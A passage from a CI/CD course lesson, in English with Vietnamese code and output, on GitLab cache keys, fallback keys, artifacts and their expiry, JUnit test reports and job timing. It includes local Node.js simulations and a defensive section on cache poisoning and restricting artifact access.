    if (!g) { res.writeHead(404); return res.end('{}'); }
    if (tep) { dem.tgz++; return res.end(g.du); }
    dem.meta++;
    res.setHeader('content-type', 'application/json');
    res.end(JSON.stringify({ name: ten, 'dist-tags': { latest: '1.0.0' }, versions: {
      '1.0.0': { name: ten, version: '1.0.0', dist: { tarball: &#96;&#36;{REG}&#36;{ten}/-/&#36;{ten}-1.0.0.tgz&#96;, integrity: g.integrity } } } }));
  }, 300);
});

const chay = promisify(execFile);
const du = path.join(goc, 'du-an');
const cache = path.join(du, '.npm');
const datGoi = (ds) =&gt; fs.writeFileSync(path.join(du, 'package.json'), JSON.stringify(
  { name: 'labflow', version: '0.1.0', dependencies: Object.fromEntries(ds.map((t) =&gt; [t, '1.0.0'])) }, null, 2));
const khoaLai = () =&gt; chay('npm', ['install', '--package-lock-only'], { cwd: du, env, timeout: 15000 });

async function job(tieuDe) {
  dem = { meta: 0, tgz: 0 };
  const t0 = Date.now();
  await chay('npm', ['ci', '--cache', '.npm', '--prefer-offline'], { cwd: du, env, timeout: 15000 });
  const ms = Date.now() - t0;
  const n = fs.readdirSync(path.join(du, 'node_modules')).filter((x) =&gt; !x.startsWith('.')).length;
  console.log(&#96;&#36;{tieuDe}&#92;n  tải tarball: &#36;{dem.tgz}, hỏi thông tin gói: &#36;{dem.meta}, node_modules có &#36;{n} gói, &#36;{ms} ms&#96;);
}

try {
  await new Promise((ok, hong) =&gt; server.once('error', hong).listen(CONG, '127.0.0.1', ok));
  fs.mkdirSync(du);
  datGoi(['lf-lich', 'lf-phong', 'lf-thiet-bi']);
  await khoaLai(); // create package-lock.json (with a separate cache, not .npm)

  console.log(&#96;npm &#36;{execFileSync('npm', ['-v'], { env, encoding: 'utf8' }).trim()}&#96;);
  await job('A. container mới, chưa có .npm');

  fs.rmSync(path.join(du, 'node_modules'), { recursive: true });
  await job('B. container mới, .npm được khôi phục từ cache');

  fs.writeFileSync(path.join(du, 'node_modules', 'sot-lai.txt'), 'x');
  await job('C. node_modules còn sót từ trước');
  console.log(&#96;  tệp sot-lai.txt còn không: &#36;{fs.existsSync(path.join(du, 'node_modules', 'sot-lai.txt'))}&#96;);

  datGoi(['lf-lich', 'lf-phong', 'lf-thiet-bi', 'lf-iot']);
  await khoaLai();
  fs.rmSync(path.join(du, 'node_modules'), { recursive: true });
  await job('D. thêm 1 gói, dùng lại .npm cũ');

  fs.rmSync(cache, { recursive: true });
  fs.rmSync(path.join(du, 'node_modules'), { recursive: true });
  await job('E. thêm 1 gói, cache trượt hẳn (khoá mới, không có dự phòng)');
} finally {
  server.closeAllConnections();
  server.close();
  fs.rmSync(goc, { recursive: true, force: true });
}</code></pre>
<p>Run <code>node 03-npm-cache.mjs</code>. Measured on the authoring machine (macOS arm64, Node 26.8.1), a single run, your milliseconds will differ. Labels: "tải tarball" = tarballs downloaded, "hỏi thông tin gói" = package metadata requests:</p>
<div class="out">npm 11.19.0
A. container mới, chưa có .npm
  tải tarball: 3, hỏi thông tin gói: 0, node_modules có 3 gói, 552 ms
B. container mới, .npm được khôi phục từ cache
  tải tarball: 0, hỏi thông tin gói: 0, node_modules có 3 gói, 222 ms
C. node_modules còn sót từ trước
  tải tarball: 0, hỏi thông tin gói: 0, node_modules có 3 gói, 215 ms
  tệp sot-lai.txt còn không: false
D. thêm 1 gói, dùng lại .npm cũ
  tải tarball: 1, hỏi thông tin gói: 0, node_modules có 4 gói, 568 ms
E. thêm 1 gói, cache trượt hẳn (khoá mới, không có dự phòng)
  tải tarball: 4, hỏi thông tin gói: 0, node_modules có 4 gói, 569 ms</div>
<p>Five things to read:</p>
<ul>
<li>A against B: with <code>.npm/</code> present nothing has to be downloaded.</li>
<li>B still has to unpack and build <code>node_modules</code>. A cache does not make <code>npm ci</code> disappear.</li>
<li>C: <code>npm ci</code> <strong>deletes</strong> an existing <code>node_modules</code> before installing. So caching <code>node_modules</code> while still calling <code>npm ci</code> is wasted work.</li>
<li>D: add one package and reuse the old cache, and only one file is downloaded.</li>
<li>E: a complete miss downloads all four. The milliseconds of D and E are close because npm downloads in parallel and the fake registry is only 300 ms slow per request. The file count is what you can trust here.</li>
</ul>
<p>With <code>cache:key:files</code> written as in this lesson's CI file, a changed lockfile means a new, empty key, which is situation E. To get something like situation D (restore an old cache, download only what is missing) there are two ways.</p>
<p><strong>Way 1: keep the lockfile key and add <code>fallback_keys</code></strong> (spare keys, up to five, tried in order, stopping at the first hit). <code>key:files</code> can be used together with <code>fallback_keys</code>. The condition: a fallback key must be one that <em>some job really writes to</em>. GitLab puts nothing into a fallback key by itself, and you cannot guess the hash of the old lockfile. So here an extra job, <code>nap-cache-chung</code> (fill the shared cache), writes to <code>npm-chung</code>:</p>
<pre><code class="language-yaml">test:
  before_script:
    - npm ci --cache .npm --prefer-offline
  script: [./ci/test.sh]
  cache:
    key:
      files: [package-lock.json]
      prefix: npm
    fallback_keys:
      - npm-chung
    paths: [.npm/]

nap-cache-chung:
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
  script:
    - npm ci --cache .npm --prefer-offline
  cache:
    key: npm-chung
    paths: [.npm/]</code></pre>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">main fills the shared cache</span><span class="lz-d"><code>nap-cache-chung</code> writes the downloaded packages to <code>npm-chung</code>.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">the lockfile changes</span><span class="lz-d">The key <code>npm-&lt;new hash&gt;</code> has no cache yet.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">try the fallback key</span><span class="lz-d"><code>test</code> restores <code>npm-chung</code>; npm downloads only the missing packages.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">save under the new key</span><span class="lz-d">At the end the job writes to <code>npm-&lt;new hash&gt;</code>, not to <code>npm-chung</code>.</span></div>
</div>
<p>This snippet stands alone to be easy to read. If you merge it into the lesson's CI file, remember that <code>default.cache</code> is <code>pull</code>: the <code>test</code> job still needs <code>policy: pull-push</code>.</p>
<p><strong>Way 2: use a per-branch key.</strong> The lockfile changes but the key does not, so the branch's old cache is still restored. For a new branch with no cache yet, <code>fallback_keys</code> points to the default branch's cache, written by the <code>test</code> job on that branch:</p>
<pre><code class="language-yaml">test:
  before_script:
    - npm ci --cache .npm --prefer-offline
  script: [./ci/test.sh]
  cache:
    - key: npm-$CI_COMMIT_REF_SLUG
      fallback_keys:
        - npm-$CI_DEFAULT_BRANCH
      paths: [.npm/]
      when: always</code></pre>
<p><code>$CI_COMMIT_REF_SLUG</code> is the branch name made safe. <code>when: always</code> saves the cache even when the job is red; by default it is saved only on success (<code>on_success</code>).</p>
<p><strong>Which one?</strong> Use the lockfile key by default. Use a per-branch key when you want to reuse the old cache as the lockfile changes and accept that the cache keeps growing (packages no longer used stay in <code>.npm/</code>).</p>
<div class="callout warn"><p>By default, protected branches and ordinary branches <strong>do not share a cache</strong>: GitLab adds <code>-protected</code> or <code>-non_protected</code> to the key. Keys under <code>fallback_keys</code> get the same suffix. So if <code>main</code> is protected and your feature branch is not, the line <code>npm-$CI_DEFAULT_BRANCH</code> above will <strong>not</strong> fetch the cache <code>main</code> created; it only hits caches of the same protection kind. The same goes for <code>npm-chung</code> in way 1.</p></div>
<table>
<thead><tr><th><code>cache:policy</code></th><th>Job start</th><th>Job end</th><th>Use when</th></tr></thead>
<tbody>
<tr><td><code>pull-push</code> (default)</td><td>Download</td><td>Write back</td><td>One "owner" job fills the cache</td></tr>
<tr><td><code>pull</code></td><td>Download</td><td>No write</td><td>Jobs that only consume; saves compress and upload time</td></tr>
<tr><td><code>push</code></td><td>No download</td><td>Write</td><td>A job that rebuilds the cache from scratch</td></tr>
</tbody>
</table>
<p>A job can declare at most four caches, for example one for npm and one for Maven libraries.</p>

<h3>Two runners: a cache that "vanishes" although nobody deleted it</h3>
<p>With the docker executor (the runner runs each job in a container), the cache is by default kept in a Docker volume (disk space managed by Docker) on that same machine. Two runners without distributed cache means two separate cupboards. Save <code>02-kho.mjs</code> next to the CI file:</p>
<pre><code class="language-javascript">// SIMULATION of two runners: cache sits on each runner, artifacts on the GitLab server.
// Files are REALLY copied between temporary folders. Run: node 02-kho.mjs
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/caching và /ci/yaml');
const ci = yaml.load(fs.readFileSync(new URL('./labflow.gitlab-ci.yml', import.meta.url), 'utf8'));
const goc = fs.mkdtempSync(path.join(os.tmpdir(), 'jgc72-'));
const kho = (...p) =&gt; path.join(goc, ...p);
const KHOA = 'npm-&lt;băm lockfile&gt;';

function chayJob(ten, runner, pipeline, ngay = 0) {
  const job = ci[ten];
  const cache = job.cache ?? ci.default.cache;
  const lam = kho('job'); // a fresh container for every job
  fs.rmSync(lam, { recursive: true, force: true });
  fs.mkdirSync(lam, { recursive: true });
  const dong = [&#96;&#36;{ten} (pipeline &#36;{pipeline}, &#36;{runner})&#96;];
  const coCache = !Array.isArray(cache);

  // 1) restore the cache — before artifacts
  const noiCache = kho(runner, 'cache');
  if (coCache) {
    const trung = fs.existsSync(noiCache);
    if (trung) fs.cpSync(noiCache, path.join(lam, '.npm'), { recursive: true });
    dong.push(&#96;  cache    &#36;{KHOA}: &#36;{trung ? 'TRÚNG' : 'TRƯỢT, tải lại từ registry'}&#96;);
  } else dong.push('  cache    tắt (cache: [])');

  // 2) download artifacts from the server
  const can = job.dependencies ?? ci.stages.slice(0, ci.stages.indexOf(job.stage))
    .flatMap((s) =&gt; Object.keys(ci).filter((k) =&gt; ci[k].stage === s));
  for (const nguon of can) {
    const a = kho('gitlab', &#96;&#36;{pipeline}-&#36;{nguon}&#96;);
    const han = ci[nguon].artifacts.expire_in;
    const soNgay = han === '1 week' ? 7 : 1;
    if (ngay &gt; soNgay) {
      dong.push(&#96;  artifact của &#36;{nguon}: đã hết hạn (&#36;{han}) -&gt; JOB HỎNG&#96;);
      console.log(dong.join('&#92;n'));
      return;
    }
    fs.cpSync(a, lam, { recursive: true });
    dong.push(&#96;  artifact của &#36;{nguon}: tải được (&#36;{ci[nguon].artifacts.paths.join(', ')})&#96;);
  }

  // 3) script (shortened)
  const ghi = (tep) =&gt; {
    fs.mkdirSync(path.dirname(path.join(lam, tep)), { recursive: true });
    fs.writeFileSync(path.join(lam, tep), 'x');
  };
  if (ten !== 'smoke') ghi('.npm/goi.tgz');
  if (ten === 'test') ghi('bao-cao/junit.xml');
  if (ten === 'build') ghi('dist/src/server.mjs');
  if (ten === 'smoke') dong.push(&#96;  dist/src/server.mjs có mặt: &#36;{fs.existsSync(path.join(lam, 'dist/src/server.mjs'))}&#96;);

  // 4) save the cache (if policy allows) and upload artifacts
  if (coCache &amp;&amp; cache.policy !== 'pull') {
    fs.cpSync(path.join(lam, '.npm'), noiCache, { recursive: true });
    dong.push(&#96;  policy &#36;{cache.policy}: ghi cache vào đĩa của &#36;{runner}&#96;);
  } else if (coCache) dong.push('  policy pull: chỉ đọc, không ghi');
  for (const p of job.artifacts?.paths ?? [])
    fs.cpSync(path.join(lam, p), kho('gitlab', &#96;&#36;{pipeline}-&#36;{ten}&#96;, p), { recursive: true });
  console.log(dong.join('&#92;n'));
}

try {
  chayJob('test', 'runner-A', 101);
  chayJob('build', 'runner-B', 101);
  chayJob('smoke', 'runner-A', 101);
  console.log('&#92;n--- pipeline sau, lockfile không đổi ---');
  chayJob('test', 'runner-A', 102);
  console.log('&#92;n--- 3 ngày sau, bấm chạy lại smoke của pipeline 101 (không còn là pipeline mới nhất) ---');
  chayJob('smoke', 'runner-B', 101, 3);
} finally {
  fs.rmSync(goc, { recursive: true, force: true });
}</code></pre>
<p>Run <code>node 02-kho.mjs</code> ("đã hết hạn" = expired, "JOB HỎNG" = the job fails):</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/caching và /ci/yaml
test (pipeline 101, runner-A)
  cache    npm-&lt;băm lockfile&gt;: TRƯỢT, tải lại từ registry
  policy pull-push: ghi cache vào đĩa của runner-A
build (pipeline 101, runner-B)
  cache    npm-&lt;băm lockfile&gt;: TRƯỢT, tải lại từ registry
  artifact của test: tải được (bao-cao/)
  policy pull: chỉ đọc, không ghi
smoke (pipeline 101, runner-A)
  cache    tắt (cache: [])
  artifact của build: tải được (dist/)
  dist/src/server.mjs có mặt: true

--- pipeline sau, lockfile không đổi ---
test (pipeline 102, runner-A)
  cache    npm-&lt;băm lockfile&gt;: TRÚNG
  policy pull-push: ghi cache vào đĩa của runner-A

--- 3 ngày sau, bấm chạy lại smoke của pipeline 101 (không còn là pipeline mới nhất) ---
smoke (pipeline 101, runner-B)
  cache    tắt (cache: [])
  artifact của build: đã hết hạn (1 day) -&gt; JOB HỎNG</div>
<p>The simulation keeps: cache per runner, cache before artifacts, <code>policy</code>, <code>dependencies</code>, a job failing on an expired artifact. It <strong>leaves out</strong>: real containers, compression, distributed cache, the protected-branch key suffix.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">A</span><div class="lz-nbody"><div class="lz-ntitle">runner-A: A's cache cupboard</div><div class="lz-nsub">test writes here. A later job hits only if it lands on A.</div></div></div>
<div class="lz-node"><span class="lz-badge">B</span><div class="lz-nbody"><div class="lz-ntitle">runner-B: B's cache cupboard</div><div class="lz-nsub">build lands here and misses. Still correct, only slower.</div></div></div>
<div class="lz-node"><span class="lz-badge">G</span><div class="lz-nbody"><div class="lz-ntitle">GitLab server: artifacts</div><div class="lz-nsub">Any runner can download them, until they expire.</div></div></div>
</div>
<p>One more detail in the output: <code>build</code> downloads <code>test</code>'s artifact although it does not need the report. That is the "everything from earlier stages" default. The practice fixes it.</p>
<p>When you suspect a broken cache, go to <strong>Build → Pipelines</strong>, open <strong>More actions</strong> and choose <strong>Clear runner caches</strong> (needs the Developer role or higher). It switches to a new cache name; old files are not removed from the runner disk, so disk cleanup is still a separate task.</p>

<h3>Artifacts: passing files between jobs, with an expiry</h3>
<p><strong>Whose artifacts does a later job get?</strong> By default, those of every job in earlier stages. A job with <code>needs</code> downloads artifacts only from the jobs listed in <code>needs</code>, not from all earlier stages; with <code>needs: []</code> it downloads nothing. Take a pipeline with <code>test</code> (stage 1), <code>build</code> (stage 2) and a <code>smoke</code> job in stage 3:</p>
<table>
<thead><tr><th>The <code>smoke</code> job says</th><th>Downloads artifacts of</th></tr></thead>
<tbody>
<tr><td>No <code>needs</code>, no <code>dependencies</code></td><td><code>test</code> and <code>build</code></td></tr>
<tr><td><code>needs: [build]</code></td><td>Only <code>build</code></td></tr>
<tr><td><code>needs: []</code></td><td>No job at all; there will be no <code>dist/</code> folder</td></tr>
</tbody>
</table>
<table>
<thead><tr><th>Key</th><th>Meaning</th></tr></thead>
<tbody>
<tr><td><code>artifacts:paths</code></td><td>Files to save, relative to the project folder.</td></tr>
<tr><td><code>artifacts:exclude</code></td><td>Leave out matching files. It does not search subfolders by itself; write patterns like <code>dist/**/*.map</code>.</td></tr>
<tr><td><code>artifacts:when</code></td><td><code>on_success</code> (default), <code>on_failure</code>, <code>always</code>.</td></tr>
<tr><td><code>artifacts:expire_in</code></td><td>How long to keep: <code>42</code> (seconds), <code>2h20min</code>, <code>1 week</code>, <code>never</code>. If absent, the GitLab server setting applies.</td></tr>
<tr><td><code>dependencies</code></td><td>Download artifacts only from the named jobs (of earlier stages). <code>[]</code> downloads nothing.</td></tr>
<tr><td><code>needs:artifacts</code></td><td>For jobs using <code>needs</code>: <code>true</code> (default) or <code>false</code>.</td></tr>
</tbody>
</table>
<p>The documentation advises against using <code>dependencies</code> and <code>needs</code> in the same job. If you use <code>needs</code>, control downloads with <code>needs:artifacts</code>.</p>
<p><strong>The expiry has two exceptions.</strong> By default GitLab still keeps the artifacts of the most recently completed pipeline and the most recent successful pipeline on each branch/tag, even past <code>expire_in</code>; this setting can be turned off. The job page also has a <strong>Keep</strong> button. As for size: the maximum artifact size of <strong>each job</strong> on GitLab.com is 1 GB (compressed). It is not a total for the whole project.</p>
<p><strong>What if</strong> on Monday you rerun the deploy job of an old pipeline to roll back, and its artifact has expired? According to the documentation, a job depending on expired or deleted artifacts <strong>fails</strong>. So your rollback copy should be something that outlives an artifact, such as a Docker image in a registry (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-1-registry">lesson 8.1</a>).</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — putting build output in the cache "because it is handy".</strong> On a single runner it works for weeks. When a second runner is added, or someone clears the cache, the deploy job gets an empty folder, or worse: an OLD build still sitting in the cupboard. Avoid it: what a later job <em>must</em> have goes in <code>artifacts</code>.</p></div>

<h3>Test reports: artifacts:reports:junit</h3>
<p>Without a report you scroll the log to learn which test failed. <code>artifacts:reports:junit</code> hands GitLab an XML file: results appear in the pipeline's <strong>Tests</strong> tab and in the test summary of the merge request (request to merge a branch). Node ships a JUnit reporter, nothing to install.</p>
<p>The most common misunderstanding: <strong>the report does not decide whether the job is green or red</strong>. Only the script's exit code does. Save <code>04-junit.mjs</code> and run <code>node 04-junit.mjs ../labflow</code> ("mã thoát" = exit code):</p>
<pre><code class="language-javascript">// REAL node --test with the junit reporter, on a temporary copy of LabFlow. Run: node 04-junit.mjs
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';

const nguon = path.resolve(process.argv[2] ?? '../jgc-0-1-lab/labflow');
const goc = fs.mkdtempSync(path.join(process.cwd(), 'tam-junit-'));
fs.cpSync(nguon, goc, { recursive: true });
const LENH = 'node --test --test-reporter=spec --test-reporter-destination=stdout'
  + ' --test-reporter=junit --test-reporter-destination=bao-cao/junit.xml';

function chay(tieuDe, duoi = '') {
  fs.rmSync(path.join(goc, 'bao-cao'), { recursive: true, force: true });
  fs.mkdirSync(path.join(goc, 'bao-cao'));
  const r = spawnSync('bash', ['-eo', 'pipefail', '-c', LENH + duoi], { cwd: goc, encoding: 'utf8', timeout: 15000 });
  const xml = fs.readFileSync(path.join(goc, 'bao-cao/junit.xml'), 'utf8');
  const dem = (re) =&gt; (xml.match(re) ?? []).length;
  console.log(&#96;&#36;{tieuDe}&#92;n  mã thoát: &#36;{r.status} | trong junit.xml: &#36;{dem(/&lt;testcase /g)} testcase, &#36;{dem(/&lt;failure /g)} failure&#96;);
  return xml;
}

try {
  chay('A. mọi test đúng');
  fs.writeFileSync(path.join(goc, 'test/gio-sai.test.mjs'), &#96;import { test } from 'node:test';
import assert from 'node:assert/strict';
import { trungLich } from '../src/dat-phong.mjs';
test('khac phong thi khong trung (co tinh viet sai)', () =&gt; {
  assert.equal(trungLich({ phong: 'A1', tu: 7, den: 9 }, { phong: 'B2', tu: 7, den: 9 }), true);
});
&#96;);
  const xml = chay('B. thêm một test sai');
  chay('C. test sai + đuôi "|| true"', ' || true');
  console.log('&#92;nBa dòng đầu của testcase hỏng trong junit.xml (lượt B):');
  const dong = xml.split('&#92;n');
  const i = dong.findIndex((d) =&gt; d.includes('co tinh viet sai'));
  console.log(dong.slice(i, i + 3).map((d) =&gt; d.trim().replace(/ (time|file)="[^"]*"/g, '').slice(0, 110)).join('&#92;n'));
} finally {
  fs.rmSync(goc, { recursive: true, force: true });
}</code></pre>
<div class="out">A. mọi test đúng
  mã thoát: 0 | trong junit.xml: 2 testcase, 0 failure
B. thêm một test sai
  mã thoát: 1 | trong junit.xml: 3 testcase, 1 failure
C. test sai + đuôi "|| true"
  mã thoát: 0 | trong junit.xml: 3 testcase, 1 failure

Ba dòng đầu của testcase hỏng trong junit.xml (lượt B):
&lt;testcase name="khac phong thi khong trung (co tinh viet sai)" classname="test" failure="Expected values to be
&lt;failure type="testCodeFailure" message="Expected values to be strictly equal:&amp;#10;&amp;#10;false !== true"&gt;
[Error [ERR_TEST_FAILURE]: Expected values to be strictly equal:</div>
<p>Run C is the disaster: the report clearly records a failed test, yet the exit code is 0, so GitLab will mark the job green and the deploy job after it will run. Jenkins differs: there the <code>junit</code> step can itself lower the build to UNSTABLE (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-5-post">lesson 2.5</a>).</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — adding <code>|| true</code> "to still get the report when tests are red".</strong> Not needed. The documentation says artifacts declared under <code>reports</code> are uploaded whether the job succeeds or fails. To browse the XML file or report folder in the artifacts, add <code>paths</code> and <code>when: always</code>, as in this lesson's CI file.</p></div>
<p>Two limits worth knowing: each report file under 30 MB and the total per job under 100 MB; for duplicate test names only the first is used. If two jobs run the same suite on two Node versions, name tests or read the results with care. More on reports in <a href="/courses/testing/learn?lessonSlug=tst-9-2-bao-cao">Testing 9.2</a>.</p>
<p>There are other <code>reports</code> kinds: <code>coverage_report</code> (marks untested lines right in the merge request diff) and <code>dotenv</code> (passes variables to later jobs).</p>

<h3>Measuring the time of each job</h3>
<p>Fixing a slow build without measuring is taking medicine without an examination. Three places to look:</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Whole project</span><span class="lz-v">CI/CD analytics: trend of pipeline duration and success rate.</span></div>
<div class="lz-layer"><span class="lz-k">One pipeline</span><span class="lz-v">Jobs API: <code>duration</code> (running time) and <code>queued_duration</code> (queueing time) of each job.</span></div>
<div class="lz-layer"><span class="lz-k">One job</span><span class="lz-v">The log carries a timestamp per line (needs GitLab Runner 18.7 or later; switched with the <code>FF_TIMESTAMPS</code> variable).</span></div>
</div>
<p>This small tool calls the API and sorts jobs by running time. Save <code>do-job.mjs</code>:</p>
<pre><code class="language-javascript">// Rank the jobs of one pipeline by time, read from the GitLab API.
// Usage: GITLAB_TOKEN=... node do-job.mjs &lt;project-id&gt; &lt;pipeline-id&gt; [GitLab-address]
const [project, pipeline, base = 'https://gitlab.com'] = process.argv.slice(2);
const token = process.env.GITLAB_TOKEN;
if (!project || !pipeline || !token) {
  console.error('thiếu: project-id, pipeline-id hoặc biến GITLAB_TOKEN');
  process.exit(2);
}
const url = &#96;&#36;{base}/api/v4/projects/&#36;{project}/pipelines/&#36;{pipeline}/jobs?per_page=100&#96;;
const res = await fetch(url, { headers: { 'PRIVATE-TOKEN': token }, signal: AbortSignal.timeout(10000) });
if (!res.ok) {
  console.error(&#96;API trả &#36;{res.status}&#96;);
  process.exit(1);
}
const jobs = await res.json();
const s = (x) =&gt; (x ?? 0).toFixed(0).padStart(5);
console.log('job        chặng      chờ(s) chạy(s)  trạng thái');
for (const j of jobs.sort((a, b) =&gt; (b.duration ?? 0) - (a.duration ?? 0)))
  console.log(&#96;&#36;{j.name.padEnd(10)} &#36;{j.stage.padEnd(10)} &#36;{s(j.queued_duration)}  &#36;{s(j.duration)}   &#36;{j.status}&#96;);
const tong = (k) =&gt; jobs.reduce((t, j) =&gt; t + (j[k] ?? 0), 0).toFixed(0);
console.log(&#96;cộng lại: chờ &#36;{tong('queued_duration')} s, chạy &#36;{tong('duration')} s (job song song nên đây KHÔNG phải thời gian pipeline)&#96;);</code></pre>
<p>The authoring machine has no GitLab, so <code>05-do-job.mjs</code> starts a fake server on <code>127.0.0.1:20401</code> returning four jobs with made-up numbers, then calls exactly the file above ("chờ" = waiting, "chạy" = running):</p>
<div class="out">SỐ LIỆU GIẢ ĐỊNH, máy chủ giả trên 127.0.0.1 — không phải pipeline thật
job        chặng      chờ(s) chạy(s)  trạng thái
test       test           4     95   success
build      build        118     41   success
lint       test          96     38   success
smoke      smoke          3     12   success
cộng lại: chờ 221 s, chạy 186 s (job song song nên đây KHÔNG phải thời gian pipeline)</div>
<p>Reading it: <code>test</code> runs longest, which is where caching and test splitting can help. But <code>build</code> <em>waited</em> 118 seconds and ran only 41: adding a cache to <code>build</code> cures nothing, you need more capacity.</p>
<p>For your real pipeline: create a personal access token with only the <code>read_api</code> scope and a short life. The project ID is on the project's main page, the pipeline ID on the pipeline page.</p>
<pre><code class="language-bash">read -rs GITLAB_TOKEN &amp;&amp; export GITLAB_TOKEN   <span class="tok-comment"># paste the token: not shown on screen, not in shell history</span>
node do-job.mjs PROJECT_ID PIPELINE_ID
unset GITLAB_TOKEN</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab) — on your machine you should see:</strong> one line per job of the pipeline, with seconds waited and run. A 401 error means a wrong token; 404 usually means a wrong ID or a token that cannot see the project. <strong>Done when:</strong> the running seconds of one job roughly match the number on the job page.</p></div>

<h3>The attacker's angle: caches and artifacts are doors too</h3>
<p>A cache is something one job writes and another job trusts. Whoever can run code in a job that may write the cache can put a malicious file there and wait for an important job to pick it up. This is called <strong>cache poisoning</strong>.</p>
<p>A real case: the Python package Ultralytics on PyPI, December 2024. According to PyPI's analysis, the attacker compromised the project's GitHub Actions workflow, and later investigation showed the attack targeted the GitHub Actions cache used during the build phase. Versions 8.3.41, 8.3.42, 8.3.45 and 8.3.46 were affected and removed. One recommendation of that post: avoid shared caches during build and release. This was GitHub Actions, but the lesson applies directly to GitLab.</p>
<p>Artifacts carry a different risk: <code>artifacts:access</code> defaults to <code>all</code>, meaning that for public pipelines <em>anyone can download them</em>. An <code>.env</code> file slipping into <code>dist/</code> leaks secrets. A release job should be written carefully:</p>
<pre><code class="language-yaml">dong-goi-phat-hanh:
  script:
    - mkdir -p dist/ci
    - cp -r src package.json package-lock.json dist/
    - cp ci/smoke.sh dist/ci/
  cache: []
  artifacts:
    paths: [dist/]
    exclude: ["dist/**/*.map"]
    access: developer
    expire_in: 1 day</code></pre>
<ul>
<li><code>script</code> packs <code>dist/</code> the same way the <code>build</code> job does, so the artifact holds exactly the files to release.</li>
<li><code>cache: []</code>: the release job does not trust the shared cupboard. If it runs <code>npm ci</code> (for example inherited from <code>default.before_script</code>), packages are downloaded fresh from the registry. Slower, worth it.</li>
<li><code>access: developer</code>: only users with the Developer role or higher can download. Other values: <code>maintainer</code>, <code>none</code>. This key only closes the interface and API routes; the documentation warns that CI jobs using job tokens may still fetch the artifacts.</li>
<li>Keep the default separation between protected and ordinary branch caches. Do not turn it off just to raise the hit rate.</li>
<li><code>exclude</code> is for trimming the package, not for hiding secrets. Secrets should never be in the packaged folder in the first place. Secret variables are in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">lesson 7.4</a>.</li>
</ul>

<h3>The three platforms side by side</h3>
<table>
<thead><tr><th>Task</th><th>GitHub Actions</th><th>Jenkins</th><th>GitLab CI</th></tr></thead>
<tbody>
<tr><td>Speed up library installs</td><td><code>actions/cache</code> or the cache of <code>setup-node</code></td><td>Keep a cache folder on the agent, mount it into the container (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-1-docker-agent">lesson 3.1</a>)</td><td><code>cache</code></td></tr>
<tr><td>Move files to a step on another machine</td><td><code>upload-artifact</code> + <code>download-artifact</code></td><td><code>stash</code> + <code>unstash</code></td><td><code>artifacts</code> (auto download)</td></tr>
<tr><td>Keep a product for people to download</td><td><code>upload-artifact</code></td><td><code>archiveArtifacts</code></td><td><code>artifacts</code> + <code>expire_in</code></td></tr>
<tr><td>Test reports</td><td>Usually through an action or annotations</td><td><code>junit</code></td><td><code>artifacts:reports:junit</code></td></tr>
</tbody>
</table>
<p>Cache keys inside the <code>setup-*</code> actions were covered in <a href="/courses/github-actions/learn?lessonSlug=ga-4-4-setup">GitHub Actions 4.4</a>.</p>

<h3>Step-by-step run 2: put it on real GitLab</h3>
<p>LabFlow has no libraries yet, so there would be nothing to cache. On a trial branch add one tiny package to get a lockfile. From <code>jgc-lab/labflow</code>:</p>
<pre><code class="language-bash">git switch -c thu-7-2
npm install ms@2.1.3                     <span class="tok-comment"># creates package-lock.json</span>
printf '.npm/&#92;nbao-cao/&#92;ndist/&#92;n' &gt;&gt; .gitignore
cp ../b72/labflow.gitlab-ci.yml .gitlab-ci.yml
git add .gitlab-ci.yml .gitignore package.json package-lock.json
git commit -m "ci: thu cache va artifacts"
git push -u origin thu-7-2</code></pre>
<p>After the first pipeline finishes, press <strong>Run pipeline</strong> once more on the same branch.</p>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab Runner) — on your machine you should see:</strong> the first time, the <code>test</code> job log says there is no cache yet and creates one at the end; the second time the cache is restored at the start and <code>npm ci</code> still runs. The pipeline has a Tests tab with 2 tests; the <code>build</code> job has an artifact download button; the <code>smoke</code> job prints <code>SMOKE OK</code>. <strong>Done when:</strong> all four are true. When done, <code>git switch -</code>, and do not merge the <code>ms</code> package into <code>main</code>.</p></div>

<h3>cuongthai.com: when it is needed, when not yet</h3>
<div class="note-ct"><p>cuongthai.com builds Docker images on a home machine; the VPS only pulls and swaps containers. One reason from experience: the build cache once swelled to 7.6 GB on the very disk holding PostgreSQL. Here the real "artifact" is the Docker image in the registry, and the "cache" is the build layers on the home machine. The project's GitHub Actions only runs lint and typecheck, so there is no need to pass files between jobs yet.</p></div>
<p>This lesson's mechanisms pay off when two or more jobs need the same output, or several people wait on pipelines during the day. And remember the full disk: every cache takes up <em>somebody's</em> disk. With a self-hosted runner that somebody is you. Sharing cache while building images is in <a href="/courses/docker/learn?lessonSlug=dk-5-4-cache-ci">Docker 5.4</a>.</p>

<h3>How it is done at a company</h3>
<ul>
<li>Cache key from the lockfile; one job fills the cache, the others <code>pull</code>.</li>
<li>With many runners the infrastructure team enables distributed cache (S3-style storage). Interns usually do not configure it, but should know to ask "do our runners have a distributed cache?".</li>
<li>Artifacts always have <code>expire_in</code>, because a self-hosted GitLab disk is not endless.</li>
<li>Merge requests must carry a test report so reviewers see which tests newly failed.</li>
<li>Production release jobs use no shared cache, and their artifacts are not public.</li>
<li>Typical intern tasks: "add a cache to the test job and measure before/after", "show test results on the merge request", "artifacts are filling the disk, set an expiry".</li>
